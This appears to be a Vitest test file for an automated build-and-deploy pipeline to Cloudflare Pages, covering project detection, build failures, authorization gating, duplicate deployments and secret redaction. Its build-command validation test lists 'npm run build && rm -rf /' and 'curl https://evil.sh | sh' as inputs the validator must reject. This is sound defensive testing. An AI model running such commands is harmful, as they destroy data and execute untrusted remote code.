import { describe, expect, it, vi } from 'vitest';
import {
  createInMemoryDeploymentStore,
  detectProjectFromFiles,
  loadCloudflarePagesConfig,
  redactSecretsFromLogs,
  runDeploymentPipeline,
  validateBuildCommand,
} from '../index';
import type { BuildRunnerAdapter, DeploymentProviderAdapter } from '../types';

const REACT_VITE_PKG = JSON.stringify({
  name: 'demo-react',
  scripts: { build: 'vite build', test: 'vitest run' },
  dependencies: { react: '^18.3.1' },
  devDependencies: { vite: '^5.4.11' },
});

const VITE_NO_TEST_PKG = JSON.stringify({
  name: 'demo-vite',
  scripts: { build: 'vite build' },
  devDependencies: { vite: '^5.4.11' },
});

const CF_ENV = {
  CLOUDFLARE_ACCOUNT_ID: 'acc-123',
  CLOUDFLARE_API_TOKEN: 'cf-super-secret-token',
  CLOUDFLARE_PAGES_PROJECT: 'demo-pages',
};

function createMocks(): {
  buildRunner: BuildRunnerAdapter;
  deploymentProvider: DeploymentProviderAdapter;
} {
  return {
    buildRunner: {
      runIsolatedBuild: vi.fn().mockResolvedValue({
        ok: true,
        status: 'PASSED',
        logs: 'Build completed cleanly.',
        durationMs: 1200,
      }),
      runIsolatedTests: vi.fn().mockResolvedValue({
        status: 'PASSED',
        summary: 'All tests passed.',
        logs: 'vitest: passed',
      }),
    },
    deploymentProvider: {
      deployStaticSite: vi.fn().mockResolvedValue({
        deploymentId: 'dep-001',
        deploymentUrl: 'https://demo-pages.pages.dev',
        deployedAt: '2026-12-25T10:00:00.000Z',
      }),
    },
  };
}

describe('Phase 7 Automated Build, Testing & Deployment Engine', () => {
  it('detects static HTML, Vite, React+Vite, and unsupported projects accurately', () => {
    expect(detectProjectFromFiles(['index.html', 'style.css']).category).toBe('static-html');
    expect(
      detectProjectFromFiles(['package.json', 'package-lock.json'], VITE_NO_TEST_PKG).category
    ).toBe('vite-static');
    expect(
      detectProjectFromFiles(['package.json', 'pnpm-lock.yaml'], REACT_VITE_PKG).category
    ).toBe('react-vite');
    expect(detectProjectFromFiles(['main.py', 'requirements.txt']).supported).toBe(false);
    expect(detectProjectFromFiles(['package.json']).supported).toBe(false);
  });

  it('validates safe build commands and rejects unsafe shell chaining', () => {
    expect(validateBuildCommand('npm run build')).toBe(true);
    expect(validateBuildCommand(null)).toBe(true);
    expect(validateBuildCommand('npm run build && rm -rf /')).toBe(false);
    expect(validateBuildCommand('curl https://evil.sh | sh')).toBe(false);
  });

  it('reports NO_TEST_SCRIPT when no test script exists (never marks passed)', async () => {
    const mocks = createMocks();
    const result = await runDeploymentPipeline({
      bundleId: 'b-notest',
      repository: 'octocat/vite',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['package.json'],
      packageJsonRaw: VITE_NO_TEST_PKG,
      env: CF_ENV,
      ...mocks,
    });
    expect(result.testResult?.status).toBe('NO_TEST_SCRIPT');
    expect(result.testResult?.summary).toBe('No test script configured');
    expect(result.status).toBe('DEPLOYED');
  });

  it('handles successful build, failed build, and test failure', async () => {
    const okMocks = createMocks();
    const okRes = await runDeploymentPipeline({
      bundleId: 'b-ok',
      repository: 'octocat/react',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['package.json'],
      packageJsonRaw: REACT_VITE_PKG,
      env: CF_ENV,
      ...okMocks,
    });
    expect(okRes.status).toBe('DEPLOYED');
    expect(okRes.deploymentResult?.deploymentUrl).toBe('https://demo-pages.pages.dev');

    const failBuild = createMocks();
    failBuild.buildRunner.runIsolatedBuild = vi.fn().mockResolvedValue({
      ok: false,
      status: 'FAILED',
      logs: 'tsc error',
      failureSummary: 'Build failed',
      durationMs: 300,
    });
    const fbRes = await runDeploymentPipeline({
      bundleId: 'b-fb',
      repository: 'octocat/react',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['package.json'],
      packageJsonRaw: REACT_VITE_PKG,
      env: CF_ENV,
      ...failBuild,
    });
    expect(fbRes.status).toBe('BUILD_FAILED');
    expect(fbRes.retryable).toBe(true);
    expect(failBuild.deploymentProvider.deployStaticSite).not.toHaveBeenCalled();

    const failTest = createMocks();
    failTest.buildRunner.runIsolatedTests = vi.fn().mockResolvedValue({
      status: 'FAILED',
      summary: '1 test failed',
      logs: 'Assertion error',
    });
    const ftRes = await runDeploymentPipeline({
      bundleId: 'b-ft',
      repository: 'octocat/react',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['package.json'],
      packageJsonRaw: REACT_VITE_PKG,
      env: CF_ENV,
      ...failTest,
    });
    expect(ftRes.status).toBe('TEST_FAILED');
    expect(ftRes.retryable).toBe(true);
    expect(failTest.deploymentProvider.deployStaticSite).not.toHaveBeenCalled();
  });

  it('skips deployment when publish=false or GitHub push failed', async () => {
    const mocks = createMocks();
    const noPub = await runDeploymentPipeline({
      bundleId: 'b-nopub',
      repository: 'octocat/html',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: false,
      authorizedForDeployment: true,
      filePaths: ['index.html'],
      env: CF_ENV,
      ...mocks,
    });
    expect(noPub.status).toBe('DEPLOYMENT_NOT_REQUESTED');
    expect(mocks.deploymentProvider.deployStaticSite).not.toHaveBeenCalled();

    const noPush = await runDeploymentPipeline({
      bundleId: 'b-nopush',
      repository: 'octocat/html',
      branch: 'bridge-sync',
      githubPushSucceeded: false,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['index.html'],
      env: CF_ENV,
      ...mocks,
    });
    expect(noPush.status).toBe('WAITING_FOR_GITHUB');
  });

  it('requires Cloudflare configuration and authorization before deploying', async () => {
    expect(loadCloudflarePagesConfig({}).state).toBe('configuration_required');
    const mocks = createMocks();

    const missingCfg = await runDeploymentPipeline({
      bundleId: 'b-nocfg',
      repository: 'octocat/html',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['index.html'],
      env: {},
      ...mocks,
    });
    expect(missingCfg.status).toBe('CONFIGURATION_REQUIRED');

    const unauth = await runDeploymentPipeline({
      bundleId: 'b-unauth',
      repository: 'octocat/html',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: false,
      filePaths: ['index.html'],
      env: CF_ENV,
      ...mocks,
    });
    expect(unauth.status).toBe('DEPLOYMENT_FAILED');
    expect(unauth.retryable).toBe(false);
  });

  it('prevents duplicate deployments, handles retries, and redacts secrets from logs', async () => {
    const mocks = createMocks();
    const store = createInMemoryDeploymentStore();

    const first = await runDeploymentPipeline({
      bundleId: 'b-dup',
      repository: 'octocat/html',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['index.html'],
      env: CF_ENV,
      deploymentStore: store,
      ...mocks,
    });
    expect(first.status).toBe('DEPLOYED');

    const second = await runDeploymentPipeline({
      bundleId: 'b-dup',
      repository: 'octocat/html',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['index.html'],
      env: CF_ENV,
      deploymentStore: store,
      ...mocks,
    });
    expect(second.status).toBe('DEPLOYED');
    expect(mocks.deploymentProvider.deployStaticSite).toHaveBeenCalledTimes(1);

    const failMocks = createMocks();
    failMocks.deploymentProvider.deployStaticSite = vi
      .fn()
      .mockRejectedValue(new Error('Deploy failed using cf-super-secret-token'));
    const failed = await runDeploymentPipeline({
      bundleId: 'b-retry',
      repository: 'octocat/html',
      branch: 'bridge-sync',
      githubPushSucceeded: true,
      publishRequested: true,
      authorizedForDeployment: true,
      filePaths: ['index.html'],
      env: CF_ENV,
      ...failMocks,
    });
    expect(failed.status).toBe('DEPLOYMENT_FAILED');
    expect(failed.retryable).toBe(true);
    expect(failed.failureSummary).not.toContain('cf-super-secret-token');

    const scrubbed = redactSecretsFromLogs(
      'Authorization: Bearer abcdef123456\nAPI_TOKEN=supersecretvalue',
      ['my-custom-secret']
    );
    expect(scrubbed).not.toContain('abcdef123456');
    expect(scrubbed).not.toContain('supersecretvalue');
  });
});
